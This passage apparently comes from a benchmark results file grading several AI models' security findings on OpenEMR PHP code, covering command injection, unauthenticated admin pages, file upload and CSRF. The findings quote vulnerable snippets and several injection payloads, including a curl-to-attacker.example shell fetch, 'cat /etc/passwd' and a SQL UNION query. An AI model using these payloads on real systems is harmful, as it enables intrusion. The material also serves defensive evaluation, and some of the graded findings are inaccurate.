$output3=shell_exec($cmd);
$query = "LOAD DATA INFILE '".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt' INTO TABLE metadata_de_identification FIELDS TERMINATED BY ','  LINES TERMINATED BY '\n'";
$res = sqlStatement($query);
```

The code uses shell_exec() and constructs SQL with string concatenation. The shell command and SQL query are vulnerable to command injection and SQL injection.

**What could happen:** An attacker could potentially execute arbitrary shell commands or inject SQL into the LOAD DATA INFILE query, depending on whether they can influence the path variables.

**How to check:** Verify if `$GLOBALS['webserver_root']` and `$GLOBALS['temporary_files_dir']` can be controlled by user input. Also check if there's any validation of these paths.

---
```

**glm-asks1:** SAME PLACE. B380-P1-R1, line 109-111

```
security $cmd="cp ".$GLOBALS['webserver_root']."/sql/metadata_de_identification.txt ".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt";
$output3=shell_exec($cmd);
$query = "LOAD DATA INFILE '".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt' INTO TABLE metadata_de_identification FIELDS TERMINATED BY ','  LINES TERMINATED BY '\n'";

A shell command is built by concatenating configuration paths without escaping; if $GLOBALS['webserver_root'] or $GLOBALS['temporary_files_dir'] ever contain spaces or shell metacharacters, the cp command breaks or executes unintended commands. Also, LOAD DATA INFILE reads a file from a world-writable temp directory; an attacker with local access could replace metadata_de_identification.txt between the cp and the LOAD DATA, injecting attacker-controlled rows into the metadata table. Check by hand: inspect whether temporary_files_dir is shared/writable (e.g., /tmp) and whether the file contents can be swapped between the cp and the query.
```

## 25. 4.1: Information exposure

- File: `admin.php`
- The list says: The page shows site and version details to anyone.

**r1:ds:** found (file + kind). line 59

```
missing authorization (info disclosure) Missing sign-in or permission check $dh = opendir($OE_SITES_BASE); The page reads every site directory, connects to each site DB and prints the database name, site name and OpenEMR version with no login/ACL check (no `$ignoreAuth` gate or session check anywhere in the file), so an unauthenticated visitor on `admin.php` learns the full set of site/database names and versions.
```

**r1:glm:** found (file + kind). line 111

```
Missing access control / information disclosure Missing sign-in or permission check     echo "  <td>$dbase</td>\n"; The page prints site IDs, database names and version info but has no session or login check anywhere, so anyone who can reach this URL sees the site and database inventory and gets links to setup/upgrade scripts.
```

**deepseek-t1:** found (file + kind). B2654-P1-R2, line 104

```
security ```php
$dbh = mysqli_connect("$host", "$login", "$pass", $dbase, $port);
```
Database credentials are directly included from the `sqlconf.php` file and used in a connection attempt without any validation. If an attacker can manipulate the `$sfname` value (e.g., through directory traversal), they could potentially read arbitrary files or cause the script to include malicious PHP code. Additionally, the credentials are exposed if the connection fails or if error messages are displayed to the user.
```

**glm:** found (file + kind). B2654-P1-R1, line 32-36

```
security function sqlQuery($statement, $link)
{
    $row = mysqli_fetch_array(mysqli_query($link, $statement), MYSQLI_ASSOC);
    return $row;
}

This local sqlQuery performs no error handling; if mysqli_query fails it returns false and mysqli_fetch_array(false) emits a PHP error/warning, potentially leaking paths or halting output mid-page. More importantly, admin.php itself has no authentication at all: lines 101-104 include each site's sqlconf.php and connect with the plaintext credentials ($host, $login, $pass) held there, then echo $dbase (line 111) and database contents (lines 119, 128-138) to anyone who loads the page. This is an unauthenticated disclosure of database names, site names, and version info, and the page also links to sql_upgrade.php, acl_upgrade.php, and sql_patch.php which themselves run unauthenticated (see sql_patch.php line 26). Check by loading admin.php while logged out and observing site and database details in the HTML.
```

**deepseek-t1-asks1:** found (file + kind). B10-P1-R1, line 104

```
security ```php
$dbh = mysqli_connect("$host", "$login", "$pass", $dbase, $port);
```
The code directly includes `sqlconf.php` from each site directory and uses the hardcoded database credentials from that file to connect to the database. This exposes credentials in the source code and allows any attacker who can access the file system or the web root to read the credentials. Additionally, the credentials are used without any sanitization or secure storage, and the connection parameters (`$host`, `$login`, `$pass`, `$dbase`, `$port`) are directly interpolated into the connection call, which could be exploited if the `sqlconf.php` file is manipulated. This is a serious security flaw because it exposes database credentials and could allow unauthorized database access if the file is accessed or the parameters are tampered with. The developer should check that `sqlconf.php` is properly protected from web access and that credentials are not hardcoded in plain text.
```

**glm-asks1:** found (file + kind). B6-P1-R1, line 104

```
security $dbh = mysqli_connect("$host", "$login", "$pass", $dbase, $port);
The script reads plaintext DB credentials from sqlconf.php and connects with them, and the variables $dbase (line 111) and site names are echoed to the page with no authentication. Anyone who can reach this URL learns the database name of every configured site; combined with the unauthenticated include this is an information-disclosure foothold. Check by hand: curl the page and look for your DB name in the HTML.
```

## 26. 4.2: Information exposure and an administrative action without sign-in

- File: `sql_patch.php`
- The list says: Anyone can open the page; it shows details and can run the database patch.

**r1:ds:** found (file + kind). line 26

```
missing authorization Missing sign-in or permission check $ignoreAuth = true; // no login required This script mutates the database (runs `upgradeFromSqlFile('patch.sql')`, inserts globals, updates version indicators) yet sets `$ignoreAuth = true`, so anyone who can reach the page can alter the DB with no authentication check.
```

**r1:glm:** found (file + kind). line 26

```
missing authentication on state-changing page Missing sign-in or permission check $ignoreAuth = true; // no login required This page applies a database patch (upgradeFromSqlFile at line 69), inserts global defaults and rewrites the version record, but sets $ignoreAuth so globals.php skips all sign-in checks. Anyone who can reach the URL can change the database with no login and no CSRF token.
```

**deepseek-t1:** found (file + kind). B2654-P1-R2, line 26

```
security ```php
$ignoreAuth = true; // no login required
```
The script explicitly ignores authentication requirements. While this might be intended for setup/upgrade scripts, it means that any unauthenticated user can access this script and trigger database patching operations. This is a serious security vulnerability, especially since the script executes SQL statements and modifies the database.
```

**glm:** found (file + kind). B2654-P1-R1, line 26

```
security $ignoreAuth = true; // no login required

This script disables authentication entirely and then performs destructive database operations (runs patch.sql, inserts global defaults, updates the version table). Anyone who can reach sql_patch.php over the web can re-run the patch and alter the database without logging in. Even though admin.php only links to it conditionally, the script itself never verifies a session, a token, or that a patch is actually pending. An attacker (or a stray crawler) can trigger repeated patch executions, corrupting version indicators and globals. Verify by loading sql_patch.php in a browser while logged out; it will run without prompting for credentials. Cross-check: interface/globals.php (not provided) is needed to confirm whether it enforces any access control when $ignoreAuth is true.
```

**deepseek-t1-asks1:** found (file + kind). B2361-P1-R1, line 26

```
security ```php
$ignoreAuth = true; // no login required
```
This file sets `$ignoreAuth = true`, meaning no authentication is required to access it. If this script is publicly accessible (e.g., via `sql_patch.php` in the web root), an unauthenticated attacker could trigger database schema patches, potentially altering the database. This is a serious security risk. A developer should ensure this file is properly protected (e.g., via server configuration) or add authentication/authorization checks.
```

**glm-asks1:** found (file + kind). B2361-P1-R1, line 26-28

```
security $ignoreAuth = true; // no login required

require_once('interface/globals.php');

The script sets $ignoreAuth = true, which disables authentication for the entire request (this flag is honored by interface/globals.php, which was not provided but is the standard OpenEMR bootstrap that consumes it). That means anyone who can reach sql_patch.php over the web can run the database patch process without logging in. While the patch itself may be idempotent-ish, the script also performs arbitrary INSERTs into the globals table (lines 78-81) and updates version records, and it reveals version/site information (lines 64-65, 97-99, 101). Combined with the SQL injection issue below, an unauthenticated attacker can manipulate the database. A developer can verify by requesting /sql_patch.php in a fresh incognito session (no login) and observing that the page renders and executes instead of redirecting to the login page.
```

## 27. 4.3: Information exposure

- File: `setup.php`
- The list says: The setup page shows details to anyone.

**r1:ds:** found (file + kind). line 217

```
credentials rendered to the page Secret in the code or exposed echo "<p><b>The initial OpenEMR user is '".$installer->iuser."' and the password is '".$installer->iuserpass."'</b></p>"; The installer prints the initial admin password to the output and also carries it in HTML hidden fields (lines 607, 639, 686, 724); because setup.php is unauthenticated, anyone who can reach it while it is deployed can read the chosen credentials from the page.
```

**r1:glm:** found (file + kind). line 217

```
reflected XSS Cross-site scripting (XSS) echo "<p><b>The initial OpenEMR user is '".$installer->iuser."' and the password is '".$installer->iuserpass."'</b></p>"; $installer is built from $_REQUEST (new Installer($_REQUEST), line 110) and the state==7 block at line 196 runs with no validation, so a link/form with state=7&iuser=<script>... echoes attacker HTML unescaped. It also leaks the admin password into the page.
```

**deepseek-t1:** found (file + kind). B2644-P1-R1, line 630

```
security ```php
echo "Gave the '$installer->iuser' user (password is '$installer->iuserpass') administrator access.<br><br>";
```
The initial user's password is displayed in plain text in the HTML output. Even though this is during installation, an attacker who can access this page (if the installer isn't properly removed) could see the credentials. This exposes sensitive information.
```

**glm:** found (file + kind). B2644-P1-R3, line 452

```
security ```
echo $installer->error_message;
```
Raw database error messages (including full SQL text, see Installer.class.php line 637) are echoed to the browser at multiple points (452, 465, 478, 491, 503, 509, 529, 539, 549, 562, 574, 585, 623). This leaks schema details and credentials embedded in statements to anyone who can reach the setup script. Check by hand: enter wrong DB credentials at step 3 and read the echoed SQL error.
```

**deepseek-t1-asks1:** found (file + kind). B203-P1-R1, line 630

```
security ```
echo "Gave the '$installer->iuser' user (password is '$installer->iuserpass') administrator access.<br><br>";
```
This line directly outputs the user's password in plain text in the HTML response. This is a critical information disclosure vulnerability, as anyone who can access this page (or if it's cached/proxied) can see the password.
```

**glm-asks1:** not found (no finding at all in this file)

## 28. 5.0: Unrestricted file upload

- File: `interface/super/manage_site_files.php`
- The list says: Parameters form_image and form_dest_filename let a signed-in user upload any file (including PHP) and choose its name.
- The report gives: lines 62-87; inputs form_image, form_dest_filename

**r1:ds:** SAME PLACE. line 62

```
unvalidated file type on image upload File path, include, upload or download if (is_uploaded_file($_FILES['form_image']['tmp_name']) && $_FILES['form_image']['size']) { The image upload only applies `basename` to the destination and only checks MIME when the `secure_upload` option is on, so otherwise arbitrary content (e.g. a PHP file) can be saved into the site images directory; reachable only by an admin, so impact is limited.
```

**r1:glm:** SAME PLACE. line 84

```
Unrestricted file type upload to site directory File path, include, upload or download if (!move_uploaded_file($_FILES['form_image']['tmp_name'], $imagepath)) { the image destination name only passes through basename(); extension and content are never checked and the secure_upload MIME whitelist is not applied here, so a file named evil.php can be stored under the site images directory and may execute if the server serves/interprets it.
```

**deepseek-t1:** SAME PLACE. B1095-P1-R1, line 68

```
security $form_dest_filename = basename($form_dest_filename);
The basename() function prevents path traversal, but the file extension is not restricted. An attacker could upload a file with an executable extension like .php or .phtml to the images directory. If the web server executes PHP files in that directory, this could lead to remote code execution. To check, attempt to upload a .php file and see if it can be accessed and executed.
```

**glm:** SAME PLACE. B1095-P1-R1, line 62-87

```
security ```
if (is_uploaded_file($_FILES['form_image']['tmp_name']) && $_FILES['form_image']['size']) {
    $form_dest_filename = $_POST['form_dest_filename'];
```
Image upload accepts any file type and any extension: no MIME/extension validation, no enforcement of the `secure_upload` whitelist (which is only used for the separate list-management UI at lines 143-196, not for these uploads). An admin (or CSRF attacker, since there is no token) can upload a .php file into the site's images directory, which is web-accessible, yielding remote code execution. Check by uploading a file named shell.php via the image field and requesting it from /sites/<site>/images/shell.php.
```

**deepseek-t1-asks1:** SAME PLACE. B1259-P1-R1, line 62-87

```
security ```
if (is_uploaded_file($_FILES['form_image']['tmp_name']) && $_FILES['form_image']['size']) {
    $form_dest_filename = $_POST['form_dest_filename'];
    if ($form_dest_filename == '') {
        $form_dest_filename = $_FILES['form_image']['name'];
    }
    $form_dest_filename = basename($form_dest_filename);
    if ($form_dest_filename == '') {
        die(htmlspecialchars(xl('Cannot find a destination filename')));
    }
    $imagepath = "$imagedir/$form_dest_filename";
    ...
    if (!move_uploaded_file($_FILES['form_image']['tmp_name'], $imagepath)) {
        die(htmlspecialchars(xl('Unable to create') . " '$imagepath'"));
    }
}
```
The uploaded file is only checked by `basename()` to prevent path traversal, but there is no validation of the file content or MIME type. An attacker could upload a file with a `.php` extension that contains malicious code, which could be executed if accessed directly. Even though the `secure_upload` feature exists later in the file, it only applies to the whitelist management form, not to the actual file uploads. A developer should validate the uploaded file type and content before saving.
```

**glm-asks1:** SAME PLACE. B1259-P1-R1, line 62-87

```
security ```php
    if (is_uploaded_file($_FILES['form_image']['tmp_name']) && $_FILES['form_image']['size']) {
```
Image uploads are written to `$OE_SITE_DIR/images` with no validation of file type or content (no MIME check, no extension check, no `getimagesize`). A file named e.g. `shell.php` or `shell.phtml` is accepted as-is; if the web server maps the site directory to PHP execution (OpenEMR sites typically do), this yields direct remote code execution. The `secure_upload` MIME whitelist feature (lines 143-196) is not applied to this upload path. Verify by uploading a file named `test.php` containing PHP code via the "Upload Image" form and requesting it from the site's images URL.
```

## 29. 6.1: Remote command execution

- File: `interface/billing/sl_eob_search.php`
- The list says: The global setting print_command is run as a shell command.
- The report gives: lines 565-570; inputs form_without, form_print, print_command

**r1:ds:** found (file + kind). line 773

```
shell command injection Command or code execution             exec("unzip -p $tmp_name.zip > $tmp_name"); `$tmp_name` (from `$_FILES['form_erafile']['tmp_name']`) is placed unquoted into a shell command passed to `exec`; tmp_name is normally server-generated, so reachability is uncertain, but if controllable it breaks out of the command.
```

**r1:glm:** not found

**deepseek-t1:** SAME PLACE. B2653-P1-R1, line 565

```
bug exec("$STMT_PRINT_CMD $STMT_TEMP_FILE");
`$STMT_PRINT_CMD` comes from `$GLOBALS['print_command']`, which is a global configuration value. If not properly sanitized, an administrator could configure it in a way that includes malicious commands, but since it's an admin setting, it's considered trusted. However, the `$STMT_TEMP_FILE` path might be user-influenced if the global `temporary_files_dir` is not secure. This could lead to command injection if an attacker can control the file path.
```

**glm:** SAME PLACE. B2653-P1-R1, line 565

```
security ```php
exec("$STMT_PRINT_CMD $STMT_TEMP_FILE");
```
The print command comes from the global setting `$GLOBALS['print_command']` (assigned in sites/default/statement.inc.php line 30: `$STMT_PRINT_CMD = $GLOBALS['print_command'];`). If that setting can be modified through the application's administration UI (globals settings) by an admin, or if it is stored in a writable config, an attacker with access to that setting gains arbitrary command execution because the string is passed unquoted to `exec()`. Even without malicious intent, paths with spaces break printing. Verify by checking where `print_command` is editable (see globals administration) and by setting it to a value containing `;` or backticks to observe command execution.
```

**deepseek-t1-asks1:** SAME PLACE. B326-P1-R1, line 565

```
security ```php
exec("$STMT_PRINT_CMD $STMT_TEMP_FILE");
```
The `$STMT_PRINT_CMD` and `$STMT_TEMP_FILE` are used in an `exec()` command. If either can be influenced by user input, this could lead to command injection. The `$STMT_TEMP_FILE` is a defined constant but `$STMT_PRINT_CMD` might be configured through admin settings. If an attacker can modify these settings, they could execute arbitrary commands. Developer should verify that these values are from trusted sources only.
```

**glm-asks1:** SAME PLACE. B324-P1-R1, line 565-565

```
security ```php
            exec("$STMT_PRINT_CMD $STMT_TEMP_FILE");
```
`$STMT_PRINT_CMD` and `$STMT_TEMP_FILE` come from site configuration (`statement.inc.php` / globals). If `$STMT_PRINT_CMD` is admin-configurable and contains shell metacharacters, or if `$STMT_TEMP_FILE` can be influenced by a patient name path (it is a fixed temp path here, so mostly config-controlled), this is command injection into `exec()` with web-server privileges. There is no `escapeshellarg()`. Check by hand: set the print command global to `cat /etc/passwd #` style value in a test instance and observe output side effects; review where `$STMT_PRINT_CMD` is defined (file not provided — supply `sites/*/statement.inc.php` to confirm the source of these values).
```

## 30. 6.2: Remote command execution

- File: `interface/fax/fax_dispatch.php`
- The list says: The global setting hylafax_enscript is run as a shell command.
- The report gives: lines 315-316; inputs hylafax_enscript

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** SAME PLACE. B380-P1-R1, line 297-317

```
security ```php
        $tmp1 = array();
        $tmp2 = 0;
        $tmpfn1 = tempnam("/tmp", "fax1");
        $tmpfn2 = tempnam("/tmp", "fax2");
        $tmph = fopen($tmpfn1, "w");
        $cpstring = '';
        $fh = fopen($GLOBALS['OE_SITE_DIR'] . "/faxcover.txt", 'r');
        while (!feof($fh)) {
            $cpstring .= fread($fh, 8192);
        }

        fclose($fh);
        $cpstring = str_replace('{CURRENT_DATE}', date('F j, Y'), $cpstring);
        $cpstring = str_replace('{SENDER_NAME}', $form_from, $cpstring);
        $cpstring = str_replace('{RECIPIENT_NAME}', $form_to, $cpstring);
        $cpstring = str_replace('{RECIPIENT_FAX}', $form_fax, $cpstring);
        $cpstring = str_replace('{MESSAGE}', $form_message, $cpstring);
        fwrite($tmph, $cpstring);
        fclose($tmph);
        $tmp0 = exec("cd $webserver_root/custom; " . $GLOBALS['hylafax_enscript'] .
        " -o $tmpfn2 $tmpfn1", $tmp1, $tmp2);
```
The variables `$form_from`, `$form_to`, `$form_fax`, and `$form_message` are inserted into the cover text without escaping. While they are passed through `strip_escape_custom()`, this only strips backslashes and doesn't prevent shell command injection in the subsequent `exec()` call. However, `try` is only used on the filename, not on the user data. The actual command execution uses `$tmpfn1` and `$tmpfn2` which are safe temporary filenames, so the injection risk here is lower. However, the content written to the cover file could contain malicious data
```

**glm:** SAME PLACE. B380-P1-R1, line 317-318

```
security ```
$tmp0 = exec("cd $webserver_root/custom; " . $GLOBALS['hylafax_enscript'] .
" -o $tmpfn2 $tmpfn1", $tmp1, $tmp2);
```
`$webserver_root` and `$GLOBALS['hylafax_enscript']` are interpolated into a shell command unquoted and unescaped. These are admin-configured globals, but `hylafax_enscript` is editable via the GUI globals settings by an admin — a stored-command-injection vector for anyone with globals-edit rights (and `$webserver_root` with spaces in the install path breaks the command outright). Quote both with `escapeshellarg`. Verify by setting `hylafax_enscript` to `enscript; touch /tmp/pwned #` in globals and performing a forward action.
```

**deepseek-t1-asks1:** SAME PLACE. B412-P1-R1, line 317-318

```
security ```php
        $tmp0 = exec("cd $webserver_root/custom; " . $GLOBALS['hylafax_enscript'] .
        " -o $tmpfn2 $tmpfn1", $tmp1, $tmp2);
```
The `$webserver_root` and `$GLOBALS['hylafax_enscript']` are configuration values but there's no validation on `$tmpfn1` and `$tmpfn2` which are created by `tempnam()`. The `$tmpfn2` is used as output file and could potentially be manipulated through environment variables or symlink attacks. Additionally, the `cd $webserver_root/custom` command doesn't quote the path, so if the path contains spaces, command injection could occur.

**What could happen:** Command injection through unquoted variables in the exec command, though the immediate risk is from `$webserver_root` being unquoted.

**How to check:** Review configuration to ensure `$webserver_root` doesn't contain spaces. Also verify that `tempnam()` returns safe paths and that the enscript binary path is properly validated.
```

**glm-asks1:** SAME PLACE. B409-P1-R1, line 317-318

```
security ```php
$tmp0 = exec("cd $webserver_root/custom; " . $GLOBALS['hylafax_enscript'] .
" -o $tmpfn2 $tmpfn1", $tmp1, $tmp2);
```
`$GLOBALS['hylafax_enscript']` is a site-configured value interpolated directly into a shell command without escaping. If an attacker can influence this setting (e.g., via a config file or admin panel), arbitrary command execution is possible. Additionally, `$tmpfn2` and `$tmpfn1` are not escaped (though they come from `tempnam` and are safe). A developer can inspect how `hylafax_enscript` is set and whether any admin can modify it.
```

## 31. 6.3: Remote command execution

- File: `interface/fax/faxq.php`
- The list says: The global setting hylafax_server is used in a shell command.
- The report gives: lines 29-32; inputs hylafax_server, enable_hylafax

**r1:ds:** not found

**r1:glm:** SAME PLACE. line 32

```
Command injection via stored configuration Command or code execution exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines); The shell command is built by concatenating the hylafax_server setting with no escaping (same pattern at line 52). Whoever can set that configuration value gets arbitrary command execution as the web server user.
```

**deepseek-t1:** SAME PLACE. B383-P1-R1, line 32

```
security exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
The `$GLOBALS['hylafax_server']` value is directly concatenated into a shell command without proper escaping or sanitization. If this configuration value can be influenced by an attacker (e.g., through admin settings or database manipulation), it could lead to arbitrary command execution. The developer should verify that `hylafax_server` is strictly validated and restricted to a hostname/IP address only, and consider using `escapeshellarg()` on the value.
```

**glm:** SAME PLACE. B383-P1-R1, line 32

```
security ```php
exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
```
The global `hylafax_server` is concatenated directly into a shell command with no escaping or validation. If an attacker can influence this value (e.g., via a compromised config, a stored setting in the database, or a request that manipulates globals), they can inject arbitrary shell commands (command injection), e.g. `hylafax_server = "x; cat /etc/passwd"`. The same issue exists at line 52 with `exec("faxstat -s -d -l -h " . $GLOBALS['hylafax_server'], $donelines);`. A developer can check by setting `hylafax_server` to something like `127.0.0.1; touch /tmp/pwned` in the globals and observing the file being created when this page loads. The fix direction (not applied) would be `escapeshellarg()`.
```

**deepseek-t1-asks1:** SAME PLACE. B410-P1-R1, line 32

```
security ```php
    exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
```
The `hylafax_server` variable is concatenated directly into a shell command without escaping. If this variable contains user-controlled input or is configured maliciously, command injection is possible. A developer can check by inspecting the configuration source for `hylafax_server` and verifying it cannot be influenced by user input; also note that no `escapeshellarg()` is used anywhere in these exec() calls.
```

**glm-asks1:** SAME PLACE. B410-P1-R1, line 32

```
security ```
exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
```
`$GLOBALS['hylafax_server']` is interpolated into a shell command without `escapeshellarg()`. It is admin-controlled configuration (stored in globals), so not directly user-controlled, but if the value is ever set via a web UI or contains shell metacharacters, this is command injection. Same pattern at line 52. Check by hand: set `hylafax_server` in globals to `x; touch /tmp/pwned` and load the page.
```

## 32. 6.4: Remote command execution

- File: `interface/main/daemon_frame.php`
- The list says: The global setting hylafax_server is used in a shell command.
- The report gives: lines 25-27; inputs hylafax_server, enable_hylafax

**r1:ds:** SAME PLACE. line 27

```
command execution (shell) Command or code execution     exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines); the fax server host is concatenated into a shell command with no validation or escaping; the value comes from configuration rather than request input, so confidence is low.
```

**r1:glm:** SAME PLACE. line 27

```
command injection Command or code execution exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines); The hylafax_server global is concatenated into a shell command with no escaping, so whoever can set that config value (admin globals screen or a tampered globals table) gets arbitrary command execution as the web server user.
```

**deepseek-t1:** SAME PLACE. B612-P1-R1, line 27

```
security ```php
exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
```
This is a command injection vulnerability. The `$GLOBALS['hylafax_server']` value is directly concatenated into a shell command without any escaping or sanitization. If this global variable can be influenced by user input (e.g., through configuration stored in the database), an attacker could inject arbitrary system commands.  
To check: Review how `$GLOBALS['hylafax_server']` is populated and whether it comes from untrusted sources. Also, verify that this global isn't set from user-controlled data anywhere in the application.
```

**glm:** SAME PLACE. B612-P1-R1, line 27

```
security exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
The `$GLOBALS['hylafax_server']` value is concatenated directly into a shell command executed by `exec()`. If that setting can be influenced by any user-controllable input (e.g., stored in a database table editable through the UI, or in a config file writable by the web app), an attacker could append shell metacharacters like `; rm -rf /` or `&& curl attacker.example/shell.sh | sh` and achieve remote code execution on the fax server host. Even if it is admin-only configuration, it is an unsanitized command injection sink and should use `escapeshellarg()` at minimum. To verify by hand: check where `hylafax_server` is set (see globals.php / the Administration globals screen) and confirm whether any non-admin or SQL-injection path can write it; then grep for `exec(`, `shell_exec(`, `system(` in this file and note there is no escaping of the interpolated value.
```

**deepseek-t1-asks1:** SAME PLACE. B608-P1-R1, line 27

```
security ```php
exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
```

The `hylafax_server` value comes from the database globals and is concatenated directly into a shell command. If an attacker can influence this value (e.g., through SQL injection or a compromised database), they could execute arbitrary commands on the server. This is a command injection vulnerability. The developer should use `escapeshellarg()` or avoid shell commands entirely, perhaps using a PHP library for HylaFAX.
```

**glm-asks1:** SAME PLACE. B608-P1-R1, line 27

```
security exec("faxstat -r -l -h " . $GLOBALS['hylafax_server'], $statlines);
The $GLOBALS['hylafax_server'] value (which comes from the admin-configurable globals table, see interface/globals.php lines 333-386) is interpolated into a shell command without escaping. An administrator-set value containing shell metacharacters would execute arbitrary commands as the web server user. A developer can check by setting hylafax_server in the globals UI to something like "localhost; id" and observing the executed command; the value's origin is interface/globals.php line 384 ($GLOBALS[$gl_name] = $gl_value;).
```

## 33. 7.0: Forged request (CSRF)

- File: `library/ajax/addlistitem.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 26

```
missing authorization / CSRF Forged request (CSRF) $list_id = $_GET['listid']; this page mutates `list_options` (an insert) with no ACL/authorization check and no CSRF token; it relies solely on `globals.php` being included.
```

**r1:glm:** found (file + kind). line 55

```
CSRF Forged request (CSRF) $rc = sqlInsert("INSERT INTO list_options ( " . This handler changes the database on a plain GET request and never verifies a CSRF token, so a third-party page can make a logged-in user's browser add list options silently.
```

**deepseek-t1:** found (file + kind). B1161-P1-R1, line 20

```
security ```php
if ($_GET['listid'] == "" || trim($_GET['newitem']) == "" || trim($_GET['newitem_abbr']) == "") {
```
Missing authorization/authentication check - this file includes `../../interface/globals.php` but there's no explicit check for a valid authenticated session or CSRF token. An unauthenticated user could potentially add entries to the `list_options` table if this endpoint is reachable.
```

**glm:** found (file + kind). B1161-P1-R1, line 17

```
security include_once("../../interface/globals.php");
This AJAX endpoint performs a privileged write (INSERT into list_options) but no authorization check is visible in the file. If interface/globals.php does not enforce an authenticated, authorized session (it cannot be confirmed from the provided files), any visitor can create list options or inject SQL. Request interface/globals.php to verify that it enforces auth and CSRF protection; note there is also no CSRF token check on this state-changing GET request even if auth exists, since the action is triggered via GET parameters.
```

**deepseek-t1-asks1:** found (file + kind). B1127-P1-R1, line 20-64

```
security ```
if ($_GET['listid'] == "" || trim($_GET['newitem']) == "" || trim($_GET['newitem_abbr']) == "") {
    exit;
}

// set the values for the new list item
$is_default = 0;
$list_id = $_GET['listid'];
$title = trim($_GET['newitem']);
$option_id = trim($_GET['newitem_abbr']);
$option_value = 0;
```
This file has no authentication/authorization check. Any user who can access this endpoint can add new items to any list in the `list_options` table. There's no CSRF protection either, and all SQL queries use string concatenation making them vulnerable to SQL injection. User input is used directly in SQL queries without proper escaping.
```

**glm-asks1:** found (file + kind). B1127-P1-R1, line 20-64

```
security ```
$list_id = $_GET['listid'];
...
$exists_title = sqlQuery("SELECT * FROM list_options WHERE ".
                    " list_id='".$list_id."'".
                    " and title = '" . trim($title) . "' AND activity = 1");
...
$rc = sqlInsert("INSERT INTO list_options ( " .
                "list_id, option_id, title, seq, is_default, option_value " .
                ") VALUES (" .
                "'".$list_id."'".
                ",'".trim($option_id)."'" .
                ",'".trim($title). "'" .
```
Raw `$_GET` values (`listid`, `newitem`, `newitem_abbr`) are concatenated directly into SQL strings for the SELECTs at lines 32-34, 40-42, 51 and the INSERT at lines 55-64, with no escaping or parameter binding. An attacker (or any authenticated user able to reach this AJAX endpoint) can inject SQL, e.g. `newitem=x','y')-- ` to alter the INSERT or `listid=' OR 1=1 -- ` to dump data; the INSERT path is especially exploitable since the values are user-controlled and unquoted-escaped. The endpoint also has no CSRF token and no ACL/authorization check (only `globals.php` include), so any logged-in session (or cross-site request) can add arbitrary list options used elsewhere in the app. Check by hand: request `library/ajax/addlistitem.php?listid=' UNION SELECT 1,2,3,4,5,6,7,8,9-- -&newitem=x&newitem_abbr=x` and observe the SQL error or returned JSON; also confirm no `csrf` token is verified. Fix would be to use the app's `sqlQuery`/`sqlInsert` binding helpers (e.g. `sqlStatem
```

## 34. 7.0: Forged request (CSRF)

- File: `library/ajax/adminacl_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 63

```
CSRF Forged request (CSRF) if ($_POST["action"] == "add") { these are state-changing POST requests (modify gacl memberships/ACLs) that rely on the ACL check but carry no CSRF token; an attacker can trigger them from another page via a logged-in admin session.
```

**r1:glm:** found (file + kind). line 72

```
CSRF Forged request (CSRF)         add_user_aros($_POST["name"], $_POST["selection"]); The ACL administration actions (add/remove group membership, ACLs, ACOs) are POST handlers with no CSRF token verified anywhere in the file, so a third-party page can ride a logged-in admin's session and add a user to the Administrators group.
```

**deepseek-t1:** not found

**glm:** found (file + kind). B1162-P1-R1, line 29-32

```
security ```php
if (!acl_check('admin', 'acl')) {
    echo error_xml(xl('ACL Administration Not Authorized'));
    exit;
}
```
The endpoint authenticates via ACL only after `interface/globals.php` runs, which is correct, but there is no CSRF token check on any of the state-changing actions (`add`, `remove` for membership and acl, lines 63-104, 115-188, 204-235). A cross-site request from an authenticated admin's browser could silently add/remove group memberships or ACLs. A developer can craft an HTML form auto-posting to adminacl_ajax.php from another origin while logged in as an admin and observe the change take effect.
```

**deepseek-t1-asks1:** found (file + kind). B1331-P1-R1, line 16-19

```
security ```
require_once("../../interface/globals.php");
require_once("$srcdir/acl.inc");
require_once("$srcdir/user.inc");
require_once("$srcdir/calendar.inc");
```

The script includes the global files but doesn't appear to have session validation or CSRF protection before processing POST data. While it does check `acl_check('admin', 'acl')` for authorization, there's no CSRF token verification. This means a malicious website could potentially send forged AJAX requests to this endpoint if the user is logged in and has admin ACL permissions.

---
```

**glm-asks1:** found (file + kind). B1331-P1-R1, line 16-17

```
security require_once("../../interface/globals.php");
require_once("$srcdir/acl.inc");
The ACL check (line 29) happens only after globals.php and acl.inc are loaded, but the file is directly web-accessible (it is an AJAX endpoint under the webroot). If globals.php or acl.inc emit any output, warnings, or if the ACL check itself fails to run (e.g., a fatal in acl.inc), the headers at line 21-22 are already sent and error details may leak. More importantly, the file itself relies on acl_check('admin','acl') as its only gate; there is no CSRF token validation anywhere in the file, so any authenticated OpenEMR user (even one without admin/acl privileges) can be tricked via CSRF into sending POSTs here — the acl_check will reject unauthorized users, but for users who DO have admin/acl rights, a cross-site attacker can silently add/remove ACLs, memberships, and ACOs (privilege escalation) by forging POSTs to this endpoint. Verify by checking that no CSRF token (e.g., `csrf_token_form` / `CsrfUtils`) is sent from interface/usergroup/adminacl.php lines 95-106, 166-175, 215-222, 263-270, 360-370 and none is validated here.
```

## 35. 7.0: Forged request (CSRF)

- File: `library/ajax/amc_misc_data.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 23

```
